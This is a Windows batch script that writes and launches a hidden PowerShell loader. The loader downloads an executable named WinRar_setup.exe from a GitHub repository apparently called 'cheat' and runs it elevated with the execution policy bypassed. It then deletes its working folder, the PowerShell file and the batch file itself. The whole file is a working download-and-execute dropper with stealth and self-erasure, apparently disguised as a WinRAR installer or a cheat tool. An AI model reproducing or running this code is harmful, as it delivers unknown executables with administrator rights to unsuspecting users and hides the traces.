@echo off
setlocal EnableExtensions DisableDelayedExpansion

set "URL=https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe"
set "WORK_DIR=%TEMP%\WinRarPkg"
set "OUT=%WORK_DIR%\WinRar_setup.exe"
set "PS_FILE=%TEMP%\run_hidden_%RANDOM%.ps1"

(
echo $ErrorActionPreference = 'Stop'
echo [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
echo $u = '%URL%'
echo $dir = '%WORK_DIR%'
echo $f = '%OUT%'
echo $self = '%PS_FILE%'
echo try {
echo     New-Item -ItemType Directory -Path $dir -Force ^| Out-Null
echo     Invoke-WebRequest -Uri $u -OutFile $f -UseBasicParsing
echo     Start-Process -FilePath $f -Wait
echo } catch {
echo } finally {
echo     Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
echo     Remove-Item -LiteralPath $self -Force -ErrorAction SilentlyContinue
echo }
) > "%PS_FILE%"

powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File','%PS_FILE%' -Verb RunAs -WindowStyle Hidden"

start "" /b cmd.exe /c "ping 127.0.0.1 -n 2 >nul & del /f /q "%~f0""
exit /b 0
